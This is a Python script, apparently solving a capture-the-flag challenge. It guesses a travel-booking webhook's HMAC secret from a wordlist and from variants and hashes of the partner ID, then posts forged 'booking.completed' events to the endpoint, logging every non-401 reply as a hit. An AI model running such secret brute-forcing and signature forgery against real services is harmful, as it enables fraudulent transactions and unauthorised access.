import urllib.request, urllib.error, json, hmac, hashlib, time, base64
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
body=b'{"event":"booking.completed","booking_id":"bkg_0000000000000000","status":"completed"}'
def sig(secret, msg=body):
    if isinstance(secret,str): secret=secret.encode()
    return hmac.new(secret, msg, hashlib.sha256).hexdigest()
def post(partner, signature):
    r=urllib.request.Request(f"{BASE}/api/hooks/bookings/{partner}", data=body, method="POST",
        headers={"Content-Type":"application/json","Accept":"application/json","X-Fm-Signature":"v1="+signature})
    try:
        with urllib.request.urlopen(r,timeout=15) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return "ERR", str(e)[:120]

P="PA-3RYPFXUC"
globals_=["","webhook","secret","v1","webhook_secret","webhook-secret","whsec","fm","ferrymoor","Ferrymoor",
 "Ferrymoor Partners","ferrymoor-partners","ferrymoor_partners","fm-webhook","fm_webhook","fm-webhook-secret",
 "fm_webhook_secret","fm-partner-f","partner","booking","bookings","hooks","hook","settlement","worker","demo",
 "test","changeme","password","api","key","signing-key","signing_key","hmac","hmac-secret","hmac_secret",
 "platform","partner-api","partner_api","v1-webhook","v1_webhook","whsec_test","secret123","holiday","travel",
 "fmwhsec","fm-whsec","whsec_fm","whsec-fm","booking-webhook","booking_webhook","partner-webhook","partner_webhook"]
cands=[]
for s in globals_: cands.append(("global:"+repr(s), s))
# partner-derived
derived=[P,P.lower(),"whsec_"+P,"whsec_"+P.lower(),P+"_webhook",P+"-webhook","webhook_"+P,"webhook-"+P,
 "whsec-"+P,"fm_"+P,"fm-"+P,"fmwhsec_"+P,P+":webhook","webhook:"+P,P+"/webhook",
 "Nettlewharf Travel","Nettlewharf","nettlewharf","nettlewharftravel","nettlewharf-travel","NettlewharfTravel",
 "Truro","truro","highlands","Nettlewharf Travel:webhook","webhook:Nettlewharf Travel"]
for s in derived: cands.append(("derived:"+repr(s), s))
# hash-derived from partner id (hex / truncated)
for algo in (hashlib.md5, hashlib.sha1, hashlib.sha256, hashlib.sha512):
    h=algo(P.encode()).hexdigest()
    cands.append(("hash:"+algo().name+":full", h))
    cands.append(("hash:"+algo().name+":16", h[:16]))
    cands.append(("hash:"+algo().name+":32", h[:32]))
# message/format variants with candidate secrets (empty, P, name)
found=[]; n=0
for label,sec in cands:
    n+=1
    s,r=post(P, sig(sec))
    if s!=401:
        found.append((label,sec,s,r[:200])); print("HIT",label,s,r[:200])
    if s==429: print("RATE LIMIT at",n,label); break
    time.sleep(0.03)
print("tested",n,"candidates; non-401 hits:",len(found))
